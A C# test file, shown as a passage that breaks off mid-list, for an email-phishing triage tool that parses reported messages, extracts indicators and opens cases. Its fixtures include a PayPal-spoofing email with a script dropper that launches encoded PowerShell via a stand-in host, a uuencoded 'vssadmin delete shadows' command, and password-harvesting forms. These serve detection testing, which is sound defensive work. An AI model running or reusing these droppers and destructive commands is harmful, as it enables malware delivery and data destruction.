using System.Net.Http.Headers;
using System.Net.Http.Json;
using System.Security.Cryptography;
using System.Text;
using Microsoft.AspNetCore.Hosting;
using Microsoft.AspNetCore.Mvc.Testing;
using Microsoft.Extensions.Configuration;
using Microsoft.Extensions.DependencyInjection;
using NineLives.Core.Interfaces;
using NineLives.Core.Models;
using NineLives.Core.Serialization;
using NineLives.Core.Services;
using NineLives.Orchestrator.Defender;
using Xunit;

namespace NineLives.Tests;

public sealed class EmailAnalysisTests
{
    private const string Dropper = "var s = new ActiveXObject('WScript.Shell'); s.Run('powershell -enc AAAA'); // https://payload.invalid/x";

    private static readonly string Phish = $"""
        Received: from mail.attacker.example ([203.0.113.9]) by mx.contoso.com
        Authentication-Results: spf=fail (sender IP is 203.0.113.9) smtp.mailfrom=paypal.com;
         dkim=none (message not signed) header.d=none;dmarc=fail action=oreject header.from=paypal.com
        Authentication-Results: forged.example; dmarc=pass
        From: "PayPal Support" <support@paypal.com>
        Reply-To: help@secure-refund.invalid.sbs
        To: ana@contoso.com
        Subject: =?utf-8?B?{B64("Your account")}?= =?utf-8?Q?_is_limited=E2=80=AE?=
        MIME-Version: 1.0
        Content-Type: multipart/mixed; boundary="b1"

        --b1
        Content-Type: text/html; charset=utf-8
        Content-Transfer-Encoding: base64

        {B64("<html><a href=\"https://paypal-login.invalid/verify\">https://www.paypal.com/</a></html>")}
        --b1
        Content-Type: text/plain; charset=utf-8
        Content-Transfer-Encoding: quoted-printable

        Or open https://second-stage.invalid/some/long/path/that/wraps/over/the/l=
        ine/end?id=3D42 now
        --b1
        Content-Type: application/javascript; name="invoice.pdf.js"
        Content-Disposition: attachment; filename="invoice.pdf.js"
        Content-Transfer-Encoding: base64

        {B64(Dropper)}
        --b1--
        """;

    private static readonly StaticArtifactAnalyzer Analyzer = new(new IocExtractor());

    [Fact]
    public void PhishingEmail_IsReadTheWayItsRecipientSeesIt()
    {
        var result = Analyze("report.eml", Phish);

        Assert.Equal((ThreatVerdict.Malicious, "Email Message"), (result.Verdict, result.DetectedFileType));
        Assert.Equal(("Your account is limited", "ana@contoso.com"), (result.Email!.Subject.Trim(), result.Email.Recipients));
        Assert.Equal("spf=fail dkim=none dmarc=fail", result.Email.Authentication);
        Assert.Equal(["NL-MAIL-001", "NL-MAIL-004", "NL-MAIL-003", "NL-MAIL-005", "NL-MAIL-017"], result.MatchedRules.Select(r => r.RuleId));
        Assert.Contains("www.paypal.com opens paypal-login.invalid", result.MatchedRules[2].MatchedIndicators);

        var values = result.CarvedIocs.Select(i => i.Value).ToList();
        Assert.Contains("https://paypal-login.invalid/verify", values);
        Assert.Contains("https://second-stage.invalid/some/long/path/that/wraps/over/the/line/end?id=42", values);
        Assert.Contains("https://payload.invalid/x", values);
        Assert.Contains("203.0.113.9", values);
        // Neither the recipient, the brand that was imitated, nor the site that the link only pretends to open
        Assert.DoesNotContain(values, v => v.Contains("contoso.com") || v.Contains("paypal.com"));

        var attachment = Assert.Single(result.Attachments!);
        Assert.Equal(("invoice.pdf.js", "report.eml", ThreatVerdict.Malicious), (attachment.FileName, attachment.ContainedIn, attachment.Verdict));
        Assert.Equal(Convert.ToHexStringLower(SHA256.HashData(Encoding.UTF8.GetBytes(Dropper))), attachment.Sha256);
    }

    [Theory]
    [InlineData("To: Ana <ana@contoso.com>, \"Bo, Finance\" <bo@contoso.com>\r\nCc: ANA@contoso.com, cy@contoso.com", "ana@contoso.com, bo@contoso.com, cy@contoso.com")]
    [InlineData("To: undisclosed-recipients:;", "undisclosed-recipients:;")]
    [InlineData("Cc: 1@a.example, 2@a.example, 3@a.example, 4@a.example, 5@a.example, 6@a.example, 7@a.example, 8@a.example, 9@a.example, 10@a.example, 11@a.example, 12@a.example", "1@a.example, 2@a.example, 3@a.example, 4@a.example, 5@a.example, 6@a.example, 7@a.example, 8@a.example, 9@a.example, 10@a.example and 2 more")]
    [InlineData("X-Other: ana@contoso.com", null)]
    public void Email_NamesWhoItWasSentTo(string header, string? expected) =>
        Assert.Equal(expected, Analyze("a.eml", $"From: a@garden-club.org\r\nMIME-Version: 1.0\r\nSubject: Plan\r\n{header}\r\n\r\nHello").Email!.Recipients);

    /// <summary>A reply goes there, so half of an address or one in a remark would be a stranger.</summary>
    [Theory]
    [InlineData("R&D <r&d@contoso.com>", "r&d@contoso.com")]
    [InlineData("Ana <ana@contoso.com> (evil@garden-club.org)", "ana@contoso.com")]
    [InlineData("\"x@garden-club.org\" <ana@contoso.com.au>", "ana@contoso.com.au")]
    [InlineData("ana@contoso.com", "ana@contoso.com")]
    [InlineData("<mailto:o'brien@contoso.com>", "o'brien@contoso.com")]
    [InlineData("Ana", null)]
    public void SenderAddress_IsTheWholeOneInTheBrackets(string from, string? expected) =>
        Assert.Equal(expected, Analyze("a.eml", $"From: {from}\r\nMIME-Version: 1.0\r\nSubject: Plan\r\n\r\nHello").Email!.SenderAddress);

    [Fact]
    public void ForwardedAsAttachment_TheOriginalIsWhatCounts()
    {
        var report = $"""
            From: Ana <ana@contoso.com>
            To: phishing@contoso.com
            Subject: Is this real?
            Content-Type: multipart/mixed; boundary=outer

            --outer
            Content-Type: text/plain

            Please check.
            --outer
            Content-Type: message/rfc822

            {Phish}
            --outer--
            """;

        var result = Analyze("ticket.eml", report);

        Assert.Equal(ThreatVerdict.Malicious, result.Verdict);
        Assert.Empty(result.MatchedRules);
        Assert.Equal(["ticket.eml", "forwarded-message.eml", "invoice.pdf.js"], result.WithAttachments().Select(a => a.FileName));
        Assert.Contains(result.CarvedIocs, i => i.Value == "https://paypal-login.invalid/verify");
        Assert.Equal(
            ["T1566.001", "T1684.002"],
            AttackTechniqueMapper.Map([], [.. result.WithAttachments()]).Select(t => t.Id).Where(id => id is "T1566.001" or "T1684.002"));
    }

    [Theory]
    [InlineData("invoice.js", "GIF89a=1;run()", true)]
    [InlineData("scan.lnk", "x", true)]
    [InlineData("setup.iso", "x", false)]
    [InlineData("notes.txt", "Hello", null)]
    [InlineData("logo.png", "GIF89a\u0001\0\u0001\0", null)]
    public void AttachmentThatRuns_IsReportedByItsName(string name, string content, bool? isScript)
    {
        var result = Analyze("a.eml", WithAttachments((name, content)));

        Assert.Equal(isScript, result.MatchedRules.Select(r => (bool?)(r.RuleId == "NL-MAIL-005")).FirstOrDefault());
        Assert.Equal(name == "logo.png" ? 0 : 1, result.Attachments!.Count);
    }

    [Fact]
    public void AttachmentsBeyondTheLimit_DoNotMakeAnEmailLookHarmless()
    {
        var harmless = Enumerable.Range(0, 60).Select(i => ($"{i}.txt", "Hello")).ToArray();

        var many = Analyze("a.eml", WithAttachments(harmless));
        var hidden = Analyze("a.eml", WithAttachments([.. harmless, ("invoice.js", "x")]));

        Assert.Equal(ThreatVerdict.Suspicious, many.Verdict);
        Assert.Contains(many.Findings, f => f.Contains("something may have been missed"));
        Assert.Contains(hidden.MatchedRules, r => r.MatchedIndicators.Contains("invoice.js"));
    }

    [Theory]
    [InlineData("<title>Sign in to your account</title><img alt=Microsoft><form action='https://collect.invalid/x'><input type=password>", ThreatVerdict.Malicious)]
    [InlineData("<title>DHL: Sign in to track your parcel</title><input type=password>", ThreatVerdict.Suspicious)]
    [InlineData("<title>Weekly report</title><table><tr><td>42</td></tr></table>", ThreatVerdict.Benign)]
    public void AttachedWebPage_IsJudgedLikeALinkedOne(string html, ThreatVerdict expected)
    {
        var result = Analyze("a.eml", WithAttachments(("document.html", html)));

        Assert.True(result.Verdict == expected, string.Join(" | ", result.Findings));
    }

    private static string WithAttachments(params (string Name, string Content)[] attachments) =>
        "From: a@b.example\nTo: c@d.example\nSubject: x\nContent-Type: multipart/mixed; boundary=b\n\n" +
        string.Concat(attachments.Select(a => $"--b\nContent-Disposition: attachment; filename=\"{a.Name}\"\n\n{a.Content}\n")) + "--b--\n";

    /// <summary>Forms in which mail clients show something that a stricter reader does not see.</summary>
    [Theory]
    [InlineData("Content-Type: text/html; charset=utf-7\r\n\r\n+ADw-a href=+ACI-https://hidden.sbs/a+ACI-+AD4-Open+ADw-/a+AD4-")]
    [InlineData("Content-Type: text/html; name=\"body\"\r\n\r\n<a href=\"https://hidden.sbs/a\">Open</a>")]
    [InlineData("Content-Type: text/html\r\nContent-Transfer-Encoding: base64\r\n\r\nPGEgaA==\r\ncmVmPSI=aHR0cHM6Ly9oaWRkZW4uc2JzL2EiPk9wZW48L2E+")]
    public void Link_IsFoundInUnusualEncodings(string part)
    {
        var result = Analyze("a.eml", $"From: a@b.example\r\nTo: c@d.example\r\nSubject: x\r\nMIME-Version: 1.0\r\n{part}");

        Assert.Contains(result.CarvedIocs, i => i.Value == "https://hidden.sbs/a");
    }

    [Theory]
    [InlineData("\0")]
    [InlineData("X-A: \0\u0001\u0002\r\n")]
    [InlineData("X-A: %PDF-1.7 endobj\r\n")]
    public void StrangeBytesInFront_DoNotKeepAnEmailFromBeingRead(string start)
    {
        var result = Analyze("a.eml", $"{start}From: a@b.example\r\nTo: c@d.example\r\nSubject: x\r\nMIME-Version: 1.0\r\nContent-Type: text/html\r\n\r\n<a href=\"https://hidden.sbs/a\">https://www.paypal.com/</a>");

        Assert.Equal("Email Message", result.DetectedFileType);
        Assert.Contains(result.MatchedRules, r => r.RuleId == "NL-MAIL-003");
    }

    [Fact]
    public void ThousandsOfFilesOrLinksInOneEmail_StayWithinTheLimits()
    {
        static string Mail(string type, string body) => $"From: a@b.example\r\nTo: c@d.example\r\nSubject: x\r\nMIME-Version: 1.0\r\nContent-Type: {type}\r\n\r\n{body}";
        var rows = string.Concat(Enumerable.Repeat($"M{new string('A', 60)}\r\n", 20));
        var unfinished = Analyze("a.eml", Mail("text/plain", string.Concat(Enumerable.Repeat($"begin 644 a\r\n{rows}", 3000))));
        Assert.InRange(unfinished.Attachments!.Count, 1, 50);

        var links = string.Concat(Enumerable.Range(0, 3000).Select(i => $"<a href=\"https://h{i}.example/\">x</a>"));
        var padded = Analyze("a.eml", Mail("text/html", $"{links}<a href=\"https://hidden.sbs/a\">y</a>"));
        Assert.Equal(ThreatVerdict.Unknown, padded.Verdict);
        Assert.Contains(padded.Findings, f => f.Contains("more links or indicators than are kept"));

        var nested = Analyze("a.eml", WithAttachments([.. Enumerable.Range(0, 40).Select(n => ($"{n}.eml", Mail("text/html", links.Replace("https://h", $"https://m{n}x"))))]));
        Assert.InRange(nested.WithAttachments().Skip(1).Sum(a => a.CarvedIocs.Count), 1, IndicatorLimits.MaxPerUpload);
    }

    [Fact]
    public void FileWrittenIntoTheText_IsAnAttachment()
    {
        // "vssadmin delete shadows /all /quiet", as uuencode writes it
        const string file = "begin 644 run.ps1\r\nC=G-S861M:6X@9&5L971E('-H861O=W,@+V%L;\"`O<75I970\r\n`\r\nend\r\n";

        var result = Analyze("a.eml", $"From: a@b.example\r\nTo: c@d.example\r\nSubject: x\r\nMIME-Version: 1.0\r\nContent-Type: text/plain\r\n\r\nSee below.\r\n{file}Bye");

        var attachment = Assert.Single(result.Attachments!);
        Assert.Equal(("run.ps1", 35, ThreatVerdict.Suspicious), (attachment.FileName, attachment.SizeBytes, attachment.Verdict));
        Assert.Contains(result.MatchedRules, r => r.RuleId == "NL-MAIL-005");
    }

    [Theory]
    [InlineData("<p>Your access expires today. Scan the code below with your phone camera to keep it, and do not forward this message to anyone else.</p><img src=cid:a>", true)]
    [InlineData("<p>Use the QR-Code to confirm your identity. This takes a minute, and you will keep access to all your files and messages.</p><img src=cid:a>", true)]
    [InlineData("<p>Hi Ana</p><img src=cid:a>", false)]
    [InlineData("<p>Hi Ana</p><img src=cid:a><a href=\"https://www.microsoft.com/\">Microsoft</a>", false)]
    public void EmailThatRestsOnAPicture_IsNotCalledBenign(string html, bool asksToScan)
    {
        var result = Analyze("a.eml", $"From: a@b.example\r\nTo: c@d.example\r\nSubject: x\r\nMIME-Version: 1.0\r\nContent-Type: text/html\r\n\r\n{html}");

        Assert.Equal(ThreatVerdict.Unknown, result.Verdict);
        Assert.Contains(result.Findings, f => f.Contains(asksToScan ? "asks to scan a code, and none was found" : "relies on a picture. No QR code was found", StringComparison.Ordinal) && AnalysisGap.IsIn(f));
        Assert.Equal(asksToScan, result.MatchedRules.Any(r => r.RuleId == "NL-MAIL-007"));
    }

    [Theory]
    [InlineData("<p>Hi Ana, the scan of the contract is ready. I put it into the usual folder, and Ben has already signed his part of it. See you on Monday, and have a good weekend.</p><img src=cid:logo>")]
    [InlineData("<p>See you at ten.</p>")]
    [InlineData("<p>The QR code did not work, so I sent the text instead.</p>")]
    public void OrdinaryMessage_IsBenign(string html) =>
        Assert.Equal(ThreatVerdict.Benign, Analyze("a.eml", $"From: a@b.example\r\nTo: c@d.example\r\nSubject: x\r\nMIME-Version: 1.0\r\nContent-Type: text/html\r\n\r\n{html}").Verdict);

    [Fact]
    public void OrdinaryNewsletter_IsBenign()
    {
        var result = Analyze("news.eml", """
            Authentication-Results: spf=pass smtp.mailfrom=bounce.mailer.example; dkim=pass header.d=shop.example; dmarc=pass
            From: "John Chase, Shop Example" <news@shop.example>
            Reply-To: reply@mailer.example.org
            Subject: Offers of the week
            Content-Type: text/html; charset="iso-8859-1"
            Content-Transfer-Encoding: quoted-printable

            <p>Sch=F6ne Gr=FC=DFe</p><a href=3D"https://click.mailer.example.org/a?b=3D1">www.shop-example.com</a>
            <a href=3D"https://click.mailer.example.org/unsubscribe">Unsubscribe</a>
            """);

        Assert.Equal(ThreatVerdict.Benign, result.Verdict);
        Assert.DoesNotContain(result.CarvedIocs, i => i.Value.Contains("shop-example.com"));
    }

    [Theory]
    [InlineData("\"Microsoft Security\" <alert@contoso-mail.example.com>", true)]
    [InlineData("\"ceo@contoso.com\" <ceo.contoso@freemail.example>", true)]
    [InlineData("it@paypa1.example.com", true)]
    [InlineData("\"Microsoft\" <no-reply@microsoft.com>", false)]
    [InlineData("\"Apple Chase\" <a.chase@contoso.com>", false)]
    public void SenderThatImitatesSomeone_IsReported(string from, bool expected) =>
        Assert.Equal(expected, Analyze("a.eml", $"From: {from}\nSubject: Hi\nTo: b@contoso.com\n\nHello").MatchedRules.Any(r => r.RuleId == "NL-MAIL-002"));

    [Theory]
    [InlineData("https://eur01.safelinks.protection.outlook.com/?url=https%3A%2F%2Fevil.sbs%2Flogin%3Fa%3D1&data=05%7C02&reserved=0", "https://evil.sbs/login?a=1")]
    [InlineData("https://urldefense.proofpoint.com/v1/url?u=https://my-shop.evil.sbs/log_in%3Fa-b&k=x", "https://my-shop.evil.sbs/log_in?a-b")]
    [InlineData("https://urldefense.proofpoint.com/v2/url?u=https-3A__evil.sbs_log-2Din&d=DwMF&c=x", "https://evil.sbs/log-in")]
    [InlineData("https://urldefense.com/v3/__https://evil.sbs/login__;!!AbC!x$", "https://evil.sbs/login")]
    [InlineData("https://urldefense.com/v3/__https://evil.sbs/a*tom@contoso.com__;Iw!!AbC!x$", "https://evil.sbs/a#tom@contoso.com")]
    [InlineData("https://urldefense.us/v3/__https://evil.sbs/a?q=b*c&d=*2Fe__;KyU!!AbC!x$", "https://evil.sbs/a?q=b+c&d=%2Fe")]
    [InlineData("https://urldefense.com/v3/__https://evil.sbs/**B*b__;JSUlIw!!AbC!x$", "https://evil.sbs/%%%#b")]
    [InlineData("https://urldefense.com/v3/__https://evil.sbs/*b*__;w6TDvA!!AbC!x$", "https://evil.sbs/äbü")]
    [InlineData("https://urldefense.com/v3/__https://evil.sbs/**Ab**A__;w6TDvA!!AbC!x$", "https://evil.sbs/äbü")]
    [InlineData("https://urldefense.com/v3/__https://evil.sbs/a*b*c__;Iw!!AbC!x$", "https://evil.sbs/a*b*c")]
    [InlineData("https://urldefense.com/v3/__https://evil.sbs/a*b__;!!AbC!x$", "https://evil.sbs/a*b")]
    [InlineData("https://protect2.fireeye.com/url?k=df35d163-2d4a&u=http://evil.sbs/a?b=1&c=%2Fd", "http://evil.sbs/a?b=1&c=%2Fd")]
    [InlineData("https://protect2.fireeye.com/v1/url?k=df35d163-2d4a&q=1&e=cf62&u=https%3A%2F%2Fevil.sbs%2Fa%3Fb%3D1", "https://evil.sbs/a?b=1")]
    [InlineData("https://protect2.fireeye.com/v1/url?k=df35d163&q=1&e=cf62&u=https*3A*2F*2Flinkprotect.cudasvc.com*2Furl*3Fa*3Dhttps*253a*252f*252fevil.sbs*252flogin*26c*3DE", "https://evil.sbs/login")]
    [InlineData("https://protect.checkpoint.com/v2/___https://garden.example.org/a___.YXAz", "https://protect.checkpoint.com/v2/___https://garden.example.org/a___.YXAz")]
    [InlineData("https://linkprotect.cudasvc.com/url?a=https%3a%2f%2fevil.sbs%2flogin&c=E,1", "https://evil.sbs/login")]
    [InlineData("https://nam02.safelinks.protection.outlook.com/?url=https%3A%2F%2Furldefense.com%2Fv3%2F__https%3A%2F%2Fevil.sbs%2Flogin__%3B!!x&data=1", "https://evil.sbs/login")]
    // What was encoded is held to the same rules as text, so no markup comes out of it
    [InlineData("https://eur01.safelinks.protection.outlook.com/?url=https%3A%2F%2Fevil.sbs%2F%3Cimg%20src%3Dx%3E", "https://evil.sbs/")]
    [InlineData("https://eur01.safelinks.protection.outlook.com/?url=javascript%3Aalert(1", "https://eur01.safelinks.protection.outlook.com/?url=javascript%3Aalert(1")]
    public void LinkRewrittenByMailSecurity_IsUnwrapped(string link, string expected) =>
        Assert.Equal(expected, new IocExtractor().Extract($"See {link} now").First(i => i.Type == IocType.Url).Value);

    /// <summary>The victim's address behind a "#" is how many phishing pages know whom they are asking.</summary>
    [Theory]
    [InlineData("text/plain", "See https://urldefense.com/v3/__https://evil.sbs/a*tom@contoso.com__;Iw!!AbC!x$, then https://garden.example.org/b.")]
    [InlineData("text/html", "<a href=\"https://urldefense.com/v3/__https://evil.sbs/a*tom@contoso.com__;Iw!!AbC!x$\">See</a> <a href=\"https://garden.example.org/b\">then</a>")]
    public void LinkOfProofpointInAnEmail_KeepsWhatItReplaced(string type, string body)
    {
        var urls = Analyze("a.eml", $"From: a@garden.example.org\nSubject: Hi\nTo: tom@contoso.com\nContent-Type: {type}\n\n{body}").CarvedIocs.Where(i => i.Type == IocType.Url).Select(i => i.Value).Order(StringComparer.Ordinal);

        Assert.Equal(["https://evil.sbs/a#tom@contoso.com", "https://garden.example.org/b"], urls);
    }

    [Theory]
    [InlineData("<a href='https://evil.sbs/a'>x</a>", "https://evil.sbs/a")]
    [InlineData("<A title=\">\" HREF = https://evil.sbs/a >x</A>", "https://evil.sbs/a")]
    [InlineData("<a/href=\"ht\ntps&colon;&sol;/evil&period;sbs/a\">x", "https://evil.sbs/a")]
    [InlineData("<base href=\"https://evil.sbs/\"><a href=\"/a\">x</a>", "https://evil.sbs/a")]
    [InlineData("<form method=post action=\"https://evil.sbs/a\">", "https://evil.sbs/a")]
    [InlineData("<meta http-equiv=refresh content=\"0; URL='https://evil.sbs/a'\">", "https://evil.sbs/a")]
    [InlineData("<a =\" href=\"https://evil.sbs/a", "https://evil.sbs/a")]
    public void Link_IsFoundHoweverItIsWritten(string html, string expected) =>
        Assert.Equal(expected, Assert.Single(HtmlReader.Read(html).Links).Target);

    [Theory]
    [InlineData("attachment; filename=\"a \\\"b\\\"; c.exe\"", "a \"b\"; c.exe")]
    [InlineData("attachment; filename*=utf-8''R%C3%A9sum%C3%A9.exe", "Résumé.exe")]
    [InlineData("attachment; filename*0*=utf-8''long%20; filename*1=name.exe", "long name.exe")]
    [InlineData("attachment; size=3; filename=plain.exe", "plain.exe")]
    public void AttachmentName_IsReadInEveryForm(string header, string expected) =>
        Assert.Equal(expected, EmailParser.Parameter(header, "filename"));

    [Fact]
    public void HiddenDirectionMark_CannotDisguiseAProgram()
    {
        var result = Analyzer.Analyze("invoice\u202Efdp.exe", "MZ"u8);

        Assert.Contains(result.MatchedRules, r => r.RuleId == "NL-YARA-010");
        Assert.DoesNotContain('\u202E', result.FileName);
    }

    [Fact]
    public void HostileAndDamagedInput_IsReadQuicklyAndWithoutFailing()
    {
        string Repeat(string text, int bytes) => string.Concat(Enumerable.Repeat(text, bytes / text.Length));
        const int size = 500_000;
        var header = "From: a@b.example\nSubject: x\nTo: c@d.example\n";
        var nested = string.Concat(Enumerable.Range(0, 200).Select(i => $"Content-Type: multipart/mixed; boundary=b{i}\n\n--b{i}\n"));
        var clock = TimeLimit.Start();
        foreach (var mail in new[]
        {
            header + nested + Repeat("--b1\n", size),
            header + "Content-Type: multipart/mixed; boundary=b\n\n" + Repeat("--b\n", size),
            header + "Content-Type: multipart/mixed; boundary=\"\"\n\n--\n",
            header + "Content-Type: text/html\n\n" + Repeat("<", size),
            header + "Content-Type: text/html\n\n" + Repeat("<a href=\"", size),
            header + "Content-Type: text/html\n\n<a " + Repeat("\" ", size),
            header + "Content-Type: text/html\n\n" + Repeat("<a href=x>", size),
            header + "Content-Type: text/html\n\n" + Repeat("&", size),
            header + Repeat(" folded\n", size),
            header + "X: " + Repeat("=?utf-8?Q?a?= ", size),
            "Subject: " + Repeat("=?", size),
            Repeat("a:\n", size)
        })
        {
            Analyze("a.eml", mail);
        }

        TimeLimit.Check(clock, seconds: 10);
        for (var length = 0; length < Phish.Length; length += 7)
        {
            Analyze("cut.eml", Phish[..length]);
        }
    }

    [Fact]
    public async Task UploadedEmail_OpensACaseWithItsLinksInspectedAndAttachmentsListed()
    {
        await using var factory = new ApiFactory();
        using var client = await SignInAsync(factory);

        using var response = await client.PostAsJsonAsync(
            "/api/v1/artifacts/analyze", new AnalyzeSampleRequest("report.eml", Encoding.UTF8.GetBytes(Phish)), NineLivesJsonContext.Default.AnalyzeSampleRequest);
        response.EnsureSuccessStatusCode();
        var listed = Assert.Single((await client.GetFromJsonAsync("/api/v1/cases/queue", NineLivesJsonContext.Default.CaseQueueResponse))!.Cases);
        var opened = (await client.GetFromJsonAsync($"/api/v1/cases/{listed.CaseId}", NineLivesJsonContext.Default.InvestigationCase))!;

        Assert.Equal("Reported email: Your account is limited", opened.Title.Trim());
        Assert.Equal(ThreatVerdict.Malicious, opened.Verdict);
        Assert.Equal(
            (opened.Title, opened.Source, opened.Verdict, opened.RiskScore, opened.ExtractedIocs.Count, opened.CreatedAtUtc, opened.CreatedBy, opened.Status),
            (listed.Title, listed.Source, listed.Verdict, listed.RiskScore, listed.IndicatorCount, listed.CreatedAtUtc, listed.CreatedBy, listed.Status));
        Assert.Equal(["report.eml", "invoice.pdf.js"], opened.ArtifactAnalyses.Select(a => a.FileName));
        Assert.Contains(opened.PhishingInspections, i => i.OriginalUrl == "https://paypal-login.invalid/verify");
        Assert.Contains(opened.ExtractedIocs, i => i.Type == IocType.Sha256 && i.Value == opened.ArtifactAnalyses[1].Sha256);
    }

    [Fact]
    public void ReportedPhishingPrefix_WithNestedForwardedEmail_MarksOuterAsReport()
    {
        const string nestedReport = """
            From: Alice Employee <alice@contoso.com>
            To: phish-reports@contoso.com
            Subject: Reported Phishing: Fwd: Urgent invoice update
            MIME-Version: 1.0
            Content-Type: multipart/mixed; boundary="OUT"

            --OUT
            Content-Type: text/plain

            I think this is a scam!
            --OUT
            Content-Type: message/rfc822; name="forwarded.eml"

            From: Bob Coworker <bob@contoso.com>
            To: alice@contoso.com
            Subject: Fwd: Urgent invoice update
            MIME-Version: 1.0
            Content-Type: multipart/mixed; boundary="IN"

            --IN
            Content-Type: text/plain

            Forwarding this invoice.
            --IN
            Content-Type: message/rfc822; name="original.eml"

            From: Billing <billing@evil.example>
            To: bob@contoso.com
            Subject: Urgent invoice update

            Our bank details have changed. BSB 062-000 Account 987654321.
            --IN--
            --OUT--
            """;

        var result = Analyze("reported.eml", nestedReport);

        Assert.True(result.Email?.IsReport);
        var forwarded = Assert.Single(result.Attachments!);
        Assert.Equal("forwarded.eml", forwarded.FileName);
        var original = Assert.Single(forwarded.Attachments!);
        Assert.Equal("original.eml", original.FileName);
        Assert.Null(StaticArtifactAnalyzer.WordsOfReporter(
            new EmailSummary("alice@contoso.com", null, "Reported Phishing: Fwd: Urgent invoice update", ""),
            forwarded.Email!));
    }

    [Fact]
    public async Task PastedEmailSource_IsReadLikeAnUploadedEmail()
    {
        await using var factory = new ApiFactory();
        using var client = await SignInAsync(factory);

        using var response = await client.PostAsJsonAsync(
            "/api/v1/cases", new CreateCaseRequest("Pasted", "\n" + Phish, null, null, RunCyberbro: false), NineLivesJsonContext.Default.CreateCaseRequest);
        var opened = (await response.Content.ReadFromJsonAsync(NineLivesJsonContext.Default.InvestigationCase))!;

        Assert.Equal(ThreatVerdict.Malicious, opened.Verdict);
        Assert.Equal(["pasted-email", "invoice.pdf.js"], opened.ArtifactAnalyses.Select(a => a.FileName));
        Assert.Contains(opened.PhishingInspections, i => i.OriginalUrl == "https://paypal-login.invalid/verify");
        Assert.DoesNotContain(opened.ExtractedIocs, i => i.Value.Contains("contoso.com"));
    }

    /// <summary>.NET accepts these as addresses but throws when asked for the host.</summary>
    [Theory]
    [InlineData("https://bad\uFFFDhost.example/login")]
    [InlineData("https://eur01.safelinks.protection.outlook.com/?url=https%3A%2F%2Fbad%EF%BF%BDhost.example%2F")]
    public async Task LinkWithAnImpossibleHost_DoesNotStopTriage(string link)
    {
        await using var factory = new ApiFactory();
        using var client = await SignInAsync(factory);

        using var response = await client.PostAsJsonAsync(
            "/api/v1/cases", new CreateCaseRequest("Odd link", $"See {link} and https://other.invalid/x", null, null, RunCyberbro: false), NineLivesJsonContext.Default.CreateCaseRequest);
        var opened = (await response.Content.ReadFromJsonAsync(NineLivesJsonContext.Default.InvestigationCase))!;

        Assert.Contains(opened.ExtractedIocs, i => i.Value.StartsWith("https://bad", StringComparison.Ordinal));
        Assert.Contains(opened.PhishingInspections, i => i.OriginalUrl == "https://other.invalid/x");
        // The steps that follow later: hunting, choosing what to block or publish, and reading intelligence results
        var policy = factory.Services.GetRequiredService<IIndicatorPolicy>();
        Assert.NotNull(DefenderHuntingQuery.Build(opened.ExtractedIocs, new SsrfGuard(), policy));
        Assert.All(opened.ExtractedIocs, ioc => Assert.NotEqual(string.Empty, policy.GetRefusal(ioc)));
        Assert.NotNull(policy.SelectPublishable(opened with { Verdict = ThreatVerdict.Malicious }));
        Assert.Equal("text/html", (await client.GetAsync($"/cases/{opened.CaseId}")).Content.Headers.ContentType!.MediaType);
    }

    private static async Task<HttpClient> SignInAsync(ApiFactory factory)
    {
        var client = factory.CreateClient(new WebApplicationFactoryClientOptions { HandleCookies = false });
        using var signIn = await client.PostAsJsonAsync(
            "/api/v1/auth/dev-login", new DevLoginRequest("ana@contoso.com", null, [NineLivesRoles.SocAnalyst]), NineLivesJsonContext.Default.DevLoginRequest);
        client.DefaultRequestHeaders.Authorization = new AuthenticationHeaderValue(
            "Bearer", (await signIn.Content.ReadFromJsonAsync(NineLivesJsonContext.Default.DictionaryStringString))!["token"]);
        return client;
    }

    private static string B64(string text) => Convert.ToBase64String(Encoding.UTF8.GetBytes(text));

    private static StaticArtifactAnalysisResult Analyze(string name, string email) =>
        Analyzer.Analyze(name, Encoding.UTF8.GetBytes(email.ReplaceLineEndings("\r\n")));

    private sealed class ApiFactory : WebApplicationFactory<Program>
    {
        protected override void ConfigureWebHost(IWebHostBuilder builder)
        {
            builder.UseEnvironment("Testing");
            builder.ConfigureAppConfiguration((_, config) => config.AddInMemoryCollection(new Dictionary<string, string?>
            {
                ["Storage:SqliteConnectionString"] = "Data Source=:memory:",
                ["Storage:AuditLogExportPath"] = string.Empty,
                ["Kasm:DryRunMode"] = "true",
                ["Cyberbro:Enabled"] = "false",
                ["Security:EnableDevBootstrapAuth"] = "true"
            }));
        }
    }

    private const string AttachedPage = "<html><title>Sign in</title><form action='https://collect.sign-in.example.net/p'><input type=password></form></html>";
    private const string PageHeaders = "Content-Type: text/html; name=a.html\r\nContent-Disposition: attachment; filename=a.html\r\n";

    private static readonly string EncodedPage = Convert.ToBase64String(System.Text.Encoding.ASCII.GetBytes(AttachedPage));

    private static StaticArtifactAnalysisResult Read(string email) => new StaticArtifactAnalyzer(new IocExtractor()).Analyze("a.eml", System.Text.Encoding.UTF8.GetBytes(email));

    private static string Message(string body, string type = "multipart/mixed; boundary=b") =>
        $"From: Ana <ana@contoso.example>\r\nTo: bo@contoso.example\r\nSubject: Garden\r\nMIME-Version: 1.0\r\nContent-Type: {type}\r\n\r\n{body}";

    /// <summary>Whoever reports an email by sending it on passes every check, whoever wrote it.</summary>
    [Theory]
    [InlineData("FW: Payroll", "text/plain", "see below\r\n\r\n-----Original Message-----\r\nFrom: Payroll <hr@garden-club.org>\r\nSent: Friday\r\nTo: Lena\r\nSubject: Payroll\r\n\r\nPlease", true)]
    [InlineData("WG: Gehalt", "text/plain", "Von: Payroll <hr@garden-club.org>\r\nGesendet: Freitag\r\nAn: Lena\r\nBetreff: Gehalt\r\n\r\nBitte", true)]
    [InlineData("Payroll", "text/plain", "---------- Forwarded message ---------\r\nFrom: Payroll <hr@garden-club.org>\r\nDate: Friday\r\nSubject: Payroll\r\n\r\nPlease", true)]
    [InlineData("FW: Payroll", "text/html", "<div><b>From:</b> Payroll &lt;hr@garden-club.org&gt;<br><b>Sent:</b> Friday<br><b>To:</b> Lena<br><b>Subject:</b> Payroll</div><p>Please</p>", true)]
    [InlineData("RE: Payroll", "text/plain", "ok\r\n\r\nFrom: Payroll <hr@garden-club.org>\r\nSent: Friday\r\nTo: Lena\r\nSubject: Payroll\r\n\r\nPlease", false)]
    [InlineData("FW: my notes", "text/plain", "nothing is quoted here", false)]
    [InlineData("[EXTERNAL] FW: Payroll", "text/plain", "From: Payroll <hr@garden-club.org>\r\nSubject: Payroll\r\n\r\nPlease", true)]
    [InlineData("Fwd: Payroll", "text/html", "<table><tr><th>Subject: </th><td>Payroll</td></tr><tr><th>From: </th><td>Payroll &lt;hr@garden-club.org&gt;</td></tr></table><p>Please</p>", true)]
